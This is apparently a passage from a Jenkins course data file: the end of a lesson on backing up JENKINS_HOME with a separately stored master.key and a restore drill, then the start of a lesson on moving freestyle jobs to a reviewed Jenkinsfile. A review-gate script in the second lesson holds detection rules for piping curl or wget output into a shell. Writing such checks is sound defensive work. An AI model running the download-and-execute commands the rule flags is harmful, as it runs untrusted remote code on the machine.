<tr><td><code>workspace/</code></td><td>Thường không</td><td>Checkout lại được từ Git</td></tr>
<tr><td><code>war/</code>, <code>cache/</code>, <code>tools/</code>, thư mục plugin giải nén</td><td>Không</td><td>Tải lại hoặc tự sinh lại</td></tr>
</tbody>
</table>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Gói chính</div><div class="lz-nsub">Cấu hình, secrets/ trừ master.key, gói plugin, lịch sử cần giữ.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Chìa gốc, chỗ khác, người khác giữ được</div><div class="lz-nsub">master.key rất nhỏ và hiếm khi đổi.</div></div></div>
<div class="lz-node"><span class="lz-badge">C</span><div class="lz-nbody"><div class="lz-ntitle">Diễn tập phục hồi</div><div class="lz-nsub">A + B dựng lên một Jenkins thử và đăng nhập được, credential dùng được.</div></div></div>
</div>
<p>Một chi tiết về <strong>tính nhất quán</strong>: chép lúc Jenkins đang ghi có thể được một tệp dở dang. Tài liệu cho rằng snapshot (ảnh chụp tức thời của hệ tệp hoặc ổ đĩa) cho độ nhất quán tốt nhất. Trong lab, cách đơn giản là dừng Jenkins một lát rồi chép.</p>

<h3>Chạy thử từng bước 3: sao lưu và diễn tập trên thư mục giả</h3>
<div class="callout warn"><p><strong>Dùng Windows? Bước 3 và 4 chạy trong WSL</strong> (Windows Subsystem for Linux, môi trường Linux chạy trong Windows), không chạy trong PowerShell: <code>chmod</code> và <code>./06-dien-tap.sh</code> là lệnh của shell Linux. Ở bước 4, nhớ bật tích hợp WSL trong Docker Desktop. Nếu bạn dùng Git Bash:</p>
<ul>
<li>Git Bash tự đổi những đối số giống đường dẫn (<code>/h</code>, <code>/s/...</code>) thành đường dẫn Windows, làm lệnh <code>docker run</code> trỏ sai chỗ. Đặt <code>MSYS_NO_PATHCONV=1</code> ngay trước từng lệnh, ví dụ <code>MSYS_NO_PATHCONV=1 docker run --rm …</code>.</li>
<li>Giữ các tệp <code>.sh</code> kết thúc dòng kiểu <strong>LF</strong>, không phải CRLF (chọn ở góc dưới của trình soạn thảo). Tệp CRLF thường báo lỗi có <code>$'&#92;r'</code>.</li>
</ul></div>
<p>Lưu thành <code>05-sao-luu.sh</code> và <code>06-dien-tap.sh</code>, rồi <code>chmod +x 05-sao-luu.sh 06-dien-tap.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Sao lưu một JENKINS_HOME: gói chính KHÔNG có master.key, master.key cất riêng
set -euo pipefail
umask 077

if [ "$#" -ne 3 ]; then
  echo "cách dùng: $0 &lt;JENKINS_HOME&gt; &lt;thư mục gói chính&gt; &lt;thư mục cất khoá&gt;" &gt;&amp;2
  exit 2
fi
home=$(cd "$1" &amp;&amp; pwd)
mkdir -p "$2" "$3"
out=$(cd "$2" &amp;&amp; pwd)
keys=$(cd "$3" &amp;&amp; pwd)
stamp=$(date +%Y%m%d-%H%M%S)
list=$(mktemp)
trap 'rm -f "$list"' EXIT

cd "$home"
# -prune = không đi vào: war, cache, tools, workspace, plugin đã giải nén, master.key
find . &#92;( -path ./war -o -path ./cache -o -path ./tools -o -path ./workspace &#92;
  -o -path './plugins/*' -type d -o -path ./secrets/master.key &#92;) -prune &#92;
  -o &#92;( -type f -o -type l &#92;) -print &gt; "$list"

tar -czf "$out/jenkins-home-$stamp.tgz" -T "$list"
cp secrets/master.key "$keys/master.key"
echo "gói chính: $(wc -l &lt; "$list" | tr -d ' ') tệp"</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
# Diễn tập: sao lưu JENKINS_HOME giả, phục hồi sang chỗ khác, rồi KIỂM
# shellcheck disable=SC2016  # nháy đơn là cố ý: eval mới thay biến
set -euo pipefail
cd "$(dirname "$0")"
rm -rf dien-tap
./05-sao-luu.sh nha dien-tap/goi dien-tap/khoa-cat-rieng

archive=$(ls dien-tap/goi/*.tgz)
check() { if eval "$2"; then echo "ĐẠT   $1"; else echo "HỎNG  $1"; fi; }

# ghi danh sách ra tệp rồi mới grep: pipe vào grep -q dưới pipefail có thể báo ĐẠT nhầm
tar -tzf "$archive" &gt; dien-tap/ds.txt
check "gói chính không chứa master.key" '! grep -q "master.key" dien-tap/ds.txt'
check "gói chính không chứa workspace, war" '! grep -qE "^&#92;./(workspace|war)/" dien-tap/ds.txt'

mkdir -p dien-tap/phuc-hoi
tar -xzf "$archive" -C dien-tap/phuc-hoi
r=dien-tap/phuc-hoi

check "đủ config.xml của mọi job" &#92;
  '[ "$(cd nha &amp;&amp; find jobs -name config.xml | sort)" = "$(cd $r &amp;&amp; find jobs -name config.xml | sort)" ]'
check "đủ log của mọi build" &#92;
  '[ "$(find nha/jobs -name log | wc -l)" -eq "$(find $r/jobs -name log | wc -l)" ]'
check "có khoá dữ liệu hudson.util.Secret" '[ -f $r/secrets/hudson.util.Secret ]'
check "có master.key (chưa trả khoá về thì HỎNG)" '[ -f $r/secrets/master.key ]'

echo "-- trả master.key từ chỗ cất riêng --"
cp dien-tap/khoa-cat-rieng/master.key "$r/secrets/master.key"
check "có master.key" 'cmp -s $r/secrets/master.key nha/secrets/master.key'</code></pre>
<p>Chạy <code>./06-dien-tap.sh</code>:</p>
<div class="out">gói chính: 151 tệp
ĐẠT   gói chính không chứa master.key
ĐẠT   gói chính không chứa workspace, war
ĐẠT   đủ config.xml của mọi job
ĐẠT   đủ log của mọi build
ĐẠT   có khoá dữ liệu hudson.util.Secret
HỎNG  có master.key (chưa trả khoá về thì HỎNG)
-- trả master.key từ chỗ cất riêng --
ĐẠT   có master.key</div>
<p>Hai phép kiểm đầu ghi danh sách tệp ra <code>dien-tap/ds.txt</code> rồi mới <code>grep</code>. Nếu nối thẳng <code>! tar … | grep -q …</code>: <code>grep -q</code> thoát ngay khi thấy kết quả, <code>tar</code> còn đang ghi có thể bị ngắt bởi tín hiệu SIGPIPE, <code>pipefail</code> coi cả chuỗi lệnh là thất bại, và dấu <code>!</code> đổi thất bại đó thành "ĐẠT" dù <code>master.key</code> <em>có</em> trong gói. Gói càng lớn càng dễ dính, và có xảy ra hay không còn tuỳ bản <code>tar</code>, nên đừng dựa vào việc "chạy thử thấy đúng".</p>
<p>Dòng <code>HỎNG</code> là cố ý: nó chứng minh gói chính một mình <em>không đủ</em>. Chỉ sau khi trả <code>master.key</code> từ chỗ cất riêng, bộ phục hồi mới trọn. Cả hai script đã qua <code>shellcheck</code>:</p>
<div class="out">shellcheck 05-sao-luu.sh 06-dien-tap.sh: mã thoát 0</div>
<p>Diễn tập trên đồ giả chỉ chứng minh <em>danh sách tệp</em> đúng. Nó không chứng minh Jenkins khởi động được. Việc đó làm ở bước sau.</p>
<p>Vì sao khắt khe vậy: theo postmortem (bản tường trình sau sự cố) chính thức, ngày <strong>31/01/2017</strong> GitLab.com xoá nhầm dữ liệu trên máy cơ sở dữ liệu chính, và nhiều cơ chế sao lưu không chạy được như mọi người tưởng. Bản dùng được là một snapshot kỹ sư tạo tay khoảng 6 giờ trước đó. Bản sao lưu chưa phục hồi thử mới chỉ là lời hứa.</p>

<h3>Chạy thử từng bước 4: trên Jenkins thật của lab</h3>
<p>Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>. Đứng trong <code>jgc-lab/b13</code>. Đầu tiên chỉ nhìn, gắn volume ở chế độ chỉ đọc (<code>:ro</code>):</p>
<pre><code class="language-bash">docker run --rm -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s:ro" node:22-bookworm-slim node /s/01-soi-dia.mjs /h
docker run --rm -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s:ro" node:22-bookworm-slim node /s/02-doc-job.mjs /h</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker và không có Jenkins) — trên máy bạn, cần thấy:</strong> lệnh đầu in dung lượng theo loại, trong đó có gói plugin và plugin đã giải nén; lệnh sau liệt kê đúng các job bạn đã tạo ở các bài trước. Tên volume là <code>jgc-lab_jenkins_home</code> theo <code>compose.yaml</code> của lab; kiểm bằng <code>docker volume ls</code>. <strong>Đạt khi:</strong> bạn chỉ ra được job nào là Pipeline đọc Git và job nào chỉ nằm trong XML.</p></div>
<p>Rồi sao lưu. Thư mục <code>that/</code> sẽ chứa bí mật thật của lab: đừng đưa vào Git.</p>
<pre><code class="language-bash">docker compose -f ../lab/compose.yaml stop jenkins
docker run --rm --user root --entrypoint bash &#92;
  -v jgc-lab_jenkins_home:/h:ro -v "$PWD:/s" jenkins/jenkins:2.580.3-jdk21 &#92;
  /s/05-sao-luu.sh /h /s/that/goi /s/that/khoa
docker compose -f ../lab/compose.yaml start jenkins</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài — trên máy bạn, cần thấy:</strong> một dòng "gói chính: … tệp", một tệp <code>.tgz</code> trong <code>that/goi</code> và <code>master.key</code> trong <code>that/khoa</code>. Trên Linux các tệp này thuộc root và chỉ root đọc được. <strong>Đạt khi:</strong> <code>tar -tzf that/goi/*.tgz</code> (trên Linux: <code>sudo sh -c 'tar -tzf that/goi/*.tgz'</code>) không có dòng nào chứa <code>master.key</code>.</p></div>
<p>Cuối cùng, phục hồi sang một volume <em>mới</em> và bật một Jenkins thứ hai ở cổng 8081:</p>
<pre><code class="language-bash">docker volume create jgc_phuc_hoi
docker run --rm --user root --entrypoint bash &#92;
  -v jgc_phuc_hoi:/h -v "$PWD/that:/b:ro" jenkins/jenkins:2.580.3-jdk21 &#92;
  -c 'tar -xzf /b/goi/*.tgz -C /h &amp;&amp; cp /b/khoa/master.key /h/secrets/ &amp;&amp; chown -R 1000:1000 /h'
docker run --rm --name jgc-phuc-hoi -p 127.0.0.1:8081:8080 &#92;
  -v jgc_phuc_hoi:/var/jenkins_home jenkins/jenkins:2.580.3-jdk21</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài — trên máy bạn, cần thấy:</strong> ở <code>http://127.0.0.1:8081</code> đăng nhập được bằng tài khoản cũ, danh sách job giống bản gốc, trang Credentials còn các mục cũ. Muốn chắc bí mật <em>dùng được</em>, phải chạy một thao tác cần đến nó, ví dụ kết nối lại agent SSH; container thử không cùng mạng với agent của lab, nên phải nối nó vào mạng của Compose (lệnh ngay dưới) rồi mở lại agent. <strong>Đạt khi:</strong> bạn ghi lại được thứ nào phục hồi được, thứ nào chưa kiểm. Xong thì Ctrl+C, <code>docker volume rm jgc_phuc_hoi</code>, và xoá <code>that/</code>.</p></div>
<p><strong>Nối bản phục hồi vào mạng của lab để thử agent.</strong> Làm trước khi Ctrl+C: terminal đầu đang bận chạy Jenkins thử, nên mở <em>terminal thứ hai</em> và gõ:</p>
<pre><code class="language-bash">docker network connect jgc-lab_default jgc-phuc-hoi</code></pre>
<p><code>jgc-lab_default</code> là mạng Compose tự tạo cho lab (kiểm bằng <code>docker network ls</code>), <code>jgc-phuc-hoi</code> là tên đặt ở <code>--name</code>. Lệnh thành công thì không in gì. Sau đó vào Jenkins ở cổng 8081, mở trang của <code>agent1</code> và cho nó kết nối lại (Launch agent). Lệnh này cũng chưa chạy trong bài.</p>
<div class="callout danger"><p><strong>Chỉ làm bước này với lab.</strong> Đừng bao giờ nối bản phục hồi vào mạng có hệ thống thật: nó mang theo credential và job thật, có thể tự deploy.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "bật bản phục hồi lên cho chắc" ngay cạnh production.</strong> Bản phục hồi là một Jenkins <em>đầy đủ</em>: lịch chạy, trigger, credential và địa chỉ máy đích đều còn. Nó có thể tự chạy một job deploy lần thứ hai. Cách tránh: diễn tập trên máy cô lập, không có đường mạng tới hệ thống thật.</p></div>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu container bị xoá mà volume còn?</strong> Dữ liệu còn: ảnh Docker chỉ là chương trình, JENKINS_HOME nằm ở volume. <code>docker compose down -v</code> thì xoá cả volume, tức xoá Jenkins của bạn.</li>
<li><strong>Nếu chỉ sao lưu Jenkinsfile trong Git?</strong> Bạn dựng lại được các bước, mất credential, quyền, lịch sử và job freestyle.</li>
<li><strong>Nếu muốn cấu hình hệ thống cũng nằm trong Git?</strong> Đó là JCasC (Configuration as Code, cấu hình bằng tệp YAML), học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">bài 5.2</a>. Lịch sử build vẫn không đi theo.</li>
<li><strong>Nếu phải đặt lịch sao lưu, giữ bao nhiêu bản, nâng cấp an toàn?</strong> Học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-1-sao-luu-nang-cap">bài 10.1</a>.</li>
</ul>

<h3>cuongthai.com: có cần lo JENKINS_HOME không</h3>
<p>cuongthai.com không chạy Jenkins. Cấu hình CI ở trong repo, GitHub giữ lịch sử run, deploy bằng <code>deploy-nha.sh</code>, bí mật của app nằm trong tệp <code>.env</code> trên VPS. Nhưng câu hỏi của bài vẫn áp được: "đĩa này mất thì thứ gì không dựng lại được từ Git?". Với một người và một VPS, trả lời câu đó rồi sao lưu đúng chỗ là đủ. Dựng Jenkins chỉ đáng khi có nhu cầu thật (khách yêu cầu, mạng nội bộ, nhiều đội), vì từ ngày đó bạn có thêm một thư mục phải vá, canh đĩa và diễn tập phục hồi.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>JENKINS_HOME ở ổ đĩa riêng, có cảnh báo dung lượng trước khi đầy. Đĩa của agent (chứa workspace) cũng cần được canh.</li>
<li>Khi có báo động, xác định máy nào đầy, rồi đo bằng <code>df -h</code> và <code>du -sh … | sort -h</code> (phần "Lịch sử build chiếm đĩa") trước khi đề xuất xoá gì.</li>
<li>Mọi pipeline có luật giữ lịch sử; quản trị có thể đặt thêm luật chung (Global Build Discarders).</li>
<li>Artifact cần giữ lâu được đẩy sang kho artifact, không nằm mãi trên controller (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-5-kho-artifact">bài 10.5</a>).</li>
<li>Sao lưu tự động, chìa gốc cất riêng, diễn tập phục hồi theo lịch.</li>
<li>Rất ít người được SSH vào controller hoặc có quyền Administer.</li>
<li>Intern thường được giao: tìm job ăn đĩa, thêm <code>buildDiscarder</code> vào Jenkinsfile qua merge request (yêu cầu gộp mã), kê danh sách job còn là freestyle. Đừng tự xoá thư mục, và đừng chép <code>secrets/</code> về máy mình.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (intern/fresher) "JENKINS_HOME chứa gì?"</strong><br>Trả lời mẫu: "Cấu hình hệ thống và job dạng XML, lịch sử build và artifact, plugin, cấu hình agent và người dùng, khoá trong secrets/ và credential đã mã hoá." Hỏi tiếp: "Vì sao Jenkinsfile trong Git chưa đủ để dựng lại?" Lỗi hay gặp: chỉ nói "chứa job".</p>
<p><strong>2. (fresher) "Đĩa Jenkins đầy, bạn làm gì?"</strong><br>Trả lời mẫu: "Đo theo loại và theo job trước. Thường là artifact, log, workspace. Đặt buildDiscarder, xoá qua Jenkins, rồi đặt cảnh báo dung lượng." Hỏi tiếp: "Sao đặt giữ 5 mà vẫn còn 7?" — build giữ mãi, lần thành công và ổn định gần nhất được bảo vệ. Lỗi hay gặp: "vào rm -rf thư mục builds".</p>
<p><strong>3. (1–2 năm) "Sao lưu Jenkins thế nào?"</strong><br>Trả lời mẫu: "Cấu hình, jobs, plugin, secrets/; master.key cất riêng; bỏ war, cache, workspace; chụp nhất quán; phục hồi thử trên máy cô lập." Hỏi tiếp: "Mất master.key thì sao?" — credential không giải mã được, phải cấp lại. Lỗi hay gặp: chép cả thư mục, gồm master.key, lên chỗ ai cũng đọc được.</p>
<p><strong>4. (3+ năm) "Credential được mã hoá rồi, sao vẫn coi controller là tài sản nhạy cảm?"</strong><br>Trả lời mẫu: "Khoá giải mã nằm cùng máy. Ai đọc được hệ tệp hoặc có quyền Administer là lấy được chữ gốc. Mã hoá chỉ chống lộ lẻ tệp." Hỏi tiếp: "Giảm thiệt hại bằng gì?" — vá theo advisory, ít người quản trị, credential theo folder, bí mật ngắn hạn hoặc kho ngoài (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">bài 4.4</a>). Lỗi hay gặp: "đã mã hoá nên an toàn".</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 00-dung-nha.mjs</code>, rồi <code>node 01-soi-dia.mjs nha</code> và <code>node 02-doc-job.mjs nha</code>. Viết một câu báo cáo: job nào ăn đĩa, loại dữ liệu nào.</li>
<li>Trong <code>03-giu-build.mjs</code>, đổi <code>keepForever</code> thành luôn <code>false</code> (<code>keepForever: false</code>). Đoán <code>#1</code> sẽ thành gì rồi chạy.</li>
<li>Chạy <code>./06-dien-tap.sh</code>. Giải thích vì sao có đúng một dòng <code>HỎNG</code>.</li>
<li>Trong <code>05-sao-luu.sh</code>, tạm bỏ đoạn <code>-o -path ./secrets/master.key</code>, chạy lại diễn tập, xem dòng nào đổi. Xong thì sửa lại như cũ.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 1 nêu được <code>doi-web/labflow-deploy</code> và "artifact đã lưu"; bước 2 dòng <code>#1</code> in "XOÁ cả build"; bước 3 bạn nói được gói chính cố ý thiếu <code>master.key</code>; bước 4 <em>hai</em> dòng đổi: "gói chính không chứa master.key" chuyển từ <code>ĐẠT</code> thành <code>HỎNG</code>, và "có master.key (chưa trả khoá về thì HỎNG)" chuyển từ <code>HỎNG</code> thành <code>ĐẠT</code>.</p>
<p>Cả hai cùng một nguyên nhân: không còn <code>-prune</code> thì <code>master.key</code> nằm sẵn trong gói chính. Dòng đầu phát hiện ra nó trong danh sách tệp; dòng sau thấy nó đã có ngay khi vừa giải nén, chưa cần trả khoá về. Chữ <code>ĐẠT</code> thứ hai này là tin xấu: ai lấy được gói chính là có luôn chìa gốc.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">JENKINS_HOME (thư mục dữ liệu của Jenkins)</span><span class="v">Nơi controller giữ cấu hình, lịch sử, plugin và khoá.</span></div>
<div class="kv"><span class="k">config.xml (tệp cấu hình)</span><span class="v">Bản ghi trên đĩa của hệ thống, của từng job, folder, node.</span></div>
<div class="kv"><span class="k">Artifact (tệp kết quả)</span><span class="v">Tệp được giữ lại sau build.</span></div>
<div class="kv"><span class="k">buildDiscarder (luật bỏ build cũ)</span><span class="v">Giới hạn số build hoặc số ngày được giữ.</span></div>
<div class="kv"><span class="k">master.key (khoá gốc)</span><span class="v">Khoá mở các khoá khác trong secrets/.</span></div>
<div class="kv"><span class="k">Snapshot (ảnh chụp tức thời)</span><span class="v">Bản chụp ổ đĩa ở một thời điểm, giúp sao lưu nhất quán.</span></div>
<div class="kv"><span class="k">Restore drill (diễn tập phục hồi)</span><span class="v">Dựng thử từ bản sao lưu để biết nó dùng được.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>JENKINS_HOME là trạng thái của Jenkins; xem đường dẫn thật ở Manage Jenkins → System.</li>
<li>Mỗi job là một <code>config.xml</code>; job freestyle giữ cả lệnh trong đó.</li>
<li>Đĩa đầy thì đo theo loại và theo job; đặt <code>buildDiscarder</code>, nhớ có build được bảo vệ.</li>
<li>Bí mật được mã hoá nhưng khoá nằm cùng máy, nên đọc được cả thư mục là đọc được bí mật.</li>
<li>Sao lưu cấu hình và <code>secrets/</code>, cất <code>master.key</code> riêng, bỏ đồ dựng lại được.</li>
<li>Chỉ tin bản sao lưu đã phục hồi thử, trên một nơi cô lập.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up/Restoring</span><span class="lc-sub">Sao lưu gì, bỏ gì, luật về master.key và cách kiểm bản sao lưu.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/system-configuration/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂</span>
  <span class="lc-body"><span class="lc-title">Jenkins — System Configuration</span><span class="lc-sub">Vị trí mặc định của JENKINS_HOME và cây thư mục.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/developer/security/secrets/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Storing Secrets</span><span class="lc-sub">Bí mật được mã hoá ra sao và điều gì mã hoá không che được.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">Văn bản chính thức về CVE-2024-23897.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/script-console/" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Script Console</span><span class="lc-sub">Ai dùng được và nó với tới những gì.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Tuỳ chọn buildDiscarder.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/jenkins/blob/master/core/src/main/java/hudson/tasks/LogRotator.java" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">Jenkins source — LogRotator</span><span class="lc-sub">Chính xác build nào được bảo vệ khỏi bị xoá.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">jenkinsci/docker README</span><span class="lc-sub">Volume /var/jenkins_home của ảnh chính thức.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">GitLab — Postmortem 31/01/2017</span><span class="lc-sub">Vì sao không tin được bản sao lưu chưa thử.</span></span>
</a>
</div>
`,
    },
    {
      title: "1.4 — Freestyle jobs vs Pipeline as code|||1.4 — Freestyle job vs Pipeline dưới dạng code",
      slug: "jgc-1-4-freestyle-vs-pipeline",
      type: "LESSON",
      isFreePreview: true,
      description: "Vì sao job bấm tay không review được, đưa Jenkinsfile vào repo, Multibranch Pipeline tạo job theo nhánh, và cách chuyển dần một hệ thống toàn freestyle.",
      content: `${SL('jgc-01-4')}
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Lesson 1.4 · Freestyle and Pipeline</span>
<h2>Freestyle lives in the controller's UI; a Jenkinsfile lives in Git and is reviewed like code</h2>
<p class="lead">This lesson answers: why serious teams avoid configuring builds by clicking, how a Jenkinsfile gets into the repository, how a Multibranch Pipeline creates jobs per branch, and where to start when you inherit a system made entirely of freestyle jobs.</p>

<p>A first-week internship situation: your mentor says "the <code>labflow-deploy-staging</code> job has been running for ages, please move it to a Jenkinsfile, <em>without changing its behaviour</em>". The last part is the hard part. This lesson shows you how.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">GitHub Actions 0.3 — Reading a real workflow</a> and <a href="/courses/git/learn?lessonSlug=git-6-2-review">Git 6.2 — Review</a>: a workflow is a file in the repository, and repository changes go through a pull request so someone else sees them first. GitHub Actions gives you no other option. Jenkins <em>does</em>: it lets you click in the UI, and many older systems chose that.</p></div>

<p>Lesson <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-9-bat-dau-khi-khong-co">0.9</a> taught you to <em>recognise</em> which kind of job you are looking at, and lesson <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> showed where <code>config.xml</code> lives. Here we go further: what the difference costs you, and how to migrate.</p>

<h3>An analogy: spoken instructions and a printed schedule</h3>
<p>A <strong>freestyle job</strong> (configured by filling in boxes in the UI) is like telling the taxi dispatcher by voice: "pick up on that street this afternoon". Quick, and anyone can do it. But the next shift cannot tell who said it, when, or why it changed.</p>
<p><strong>Pipeline as code</strong> is the same schedule printed on paper: it has words, older copies to compare with, and someone signs it before it applies. That file is called the <strong>Jenkinsfile</strong>.</p>

<h3>Three places a pipeline can live</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Freestyle job</span><span class="lz-v">UI boxes, stored as <code>config.xml</code> on the controller (the coordinating machine). Every Save overwrites it.</span></div>
<div class="lz-layer"><span class="lz-k">Pipeline, "Pipeline script"</span><span class="lz-v">Pipeline code, but pasted into a UI box. It says "Pipeline" and still lives on the controller.</span></div>
<div class="lz-layer"><span class="lz-k">Pipeline, "Pipeline script from SCM"</span><span class="lz-v">A Jenkinsfile in source control (SCM = source code management, here Git). This is full pipeline as code.</span></div>
</div>
<p>The Jenkins documentation names four strengths of Pipeline over chaining freestyle jobs. <strong>Code</strong> (it can be kept in Git). <strong>Durable</strong> (it survives controller restarts, planned or not). <strong>Pausable</strong> (it can stop and wait for a human approval). <strong>Versatile</strong> (parallel branches, loops). Keeping the Jenkinsfile in Git adds three benefits: review, an audit trail of who changed what, and a single source of truth.</p>

<h3>Why UI clicks cannot be reviewed</h3>
<p>Review means someone else sees a change <em>before</em> it takes effect. In freestyle, pressing Save takes effect on the very next build. There is no gap for a second person.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Freestyle 1</span><span class="lz-t">Open Configure, edit a box</span><span class="lz-d">Only the editor sees it.</span></div>
<div class="lz-step"><span class="lz-k">Freestyle 2</span><span class="lz-t">Press Save</span><span class="lz-d">Live at once. If it is wrong, the next build already runs the wrong version.</span></div>
<div class="lz-step"><span class="lz-k">Git 1</span><span class="lz-t">Edit the Jenkinsfile on a branch</span><span class="lz-d">Nothing changes on main.</span></div>
<div class="lz-step"><span class="lz-k">Git 2</span><span class="lz-t">Open a merge request</span><span class="lz-d">Others read the diff, machines run checks.</span></div>
<div class="lz-step"><span class="lz-k">Git 3</span><span class="lz-t">Merge into main</span><span class="lz-d">Only now does main's pipeline change. To go back, revert the commit.</span></div>
</div>
<p>The <strong>Job Configuration History</strong> plugin saves a copy of <code>config.xml</code> at every change, compares two versions and restores an older job configuration. It records who made the change when Jenkins has a security policy. Very worth having on an old system. But it tells you <em>after</em> the change; it does not stop it <em>before</em>.</p>

<h3>Step by step 1: see a change before it runs</h3>
<p>Create <code>jgc-lab/b14</code>, save this as <code>01-review.sh</code> and run <code>bash 01-review.sh</code> (on Windows use Git Bash). It creates a temporary Git repository, then plays a teammate who "fixes" CI in time for a demo.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# A pipeline change kept in Git: visible BEFORE it runs on main
set -euo pipefail
cd "$(dirname "$0")"
rm -rf kho &amp;&amp; git init -q -b main kho &amp;&amp; cd kho
export GIT_AUTHOR_NAME=An GIT_AUTHOR_EMAIL=an@example.com GIT_COMMITTER_NAME=An GIT_COMMITTER_EMAIL=an@example.com
export GIT_AUTHOR_DATE='2026-12-01T09:00:00+07:00' GIT_COMMITTER_DATE='2026-12-01T09:00:00+07:00'
cat &gt; Jenkinsfile &lt;&lt;'JF'
pipeline {
  agent { label 'linux' }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
  }
}
JF
git add Jenkinsfile &amp;&amp; git commit -qm 'ci: them pipeline test'
git switch -qc sua-cho-kip-demo
sed 's#./ci/test.sh#./ci/test.sh || true#' Jenkinsfile &gt; moi &amp;&amp; mv moi Jenkinsfile
git commit -qam 'fix ci'
echo '== Người review thấy đúng chừng này =='
git diff main...sua-cho-kip-demo -- Jenkinsfile | tail -n +3
echo '== Nhánh main vẫn nguyên =='
git show main:Jenkinsfile | grep 'sh '
git diff main...sua-cho-kip-demo &gt; ../01-thay-doi.diff</code></pre>
<p>Real output from the authoring machine (macOS arm64). The script's own headings are in Vietnamese: the first reads "this is all the reviewer sees", the second "main is untouched":</p>
<div class="out">== Người review thấy đúng chừng này ==
--- a/Jenkinsfile
+++ b/Jenkinsfile
@@ -3,7 +3,7 @@ pipeline {
   stages {
     stage('Test') {
       steps {
-        sh './ci/test.sh'
+        sh './ci/test.sh || true'
       }
     }
   }
== Nhánh main vẫn nguyên ==
        sh './ci/test.sh'</div>
<p><code>||</code> followed by <code>true</code> means "if the previous command fails, call it a success". A red test turns green. A reviewer sees it in one line.</p>
<p>Because the pipeline is text, a <em>machine</em> can read it too. Save <code>02-cong-review.mjs</code> next to it:</p>
<pre><code class="language-javascript">// The pipeline is TEXT, so a machine can read it before merge. Run: node 02-cong-review.mjs 01-thay-doi.diff
import fs from 'node:fs';

const rules = [
  [/&#92;|&#92;|&#92;s*true&#92;b/, 'lệnh hỏng bị nuốt (|| true)'],
  [/(curl|wget)&#92;b.*&#92;|&#92;s*(ba)?sh&#92;b/, 'tải script từ mạng rồi chạy ngay'],
  [/disable.*test|-DskipTests/i, 'tắt test'],
];

const added = fs.readFileSync(process.argv[2], 'utf8')
  .split('&#92;n')
  .filter((l) =&gt; l.startsWith('+') &amp;&amp; !l.startsWith('+++'));

let found = 0;
for (const line of added) {
  for (const [re, why] of rules) {
    if (re.test(line)) { found++; console.log(&#96;CHẶN: &#36;{why}&#92;n      &#36;{line.slice(1).trim()}&#96;); }
  }
}
console.log(&#96;dòng thêm: &#36;{added.length}, vi phạm: &#36;{found}&#96;);
process.exitCode = found ? 1 : 0;</code></pre>
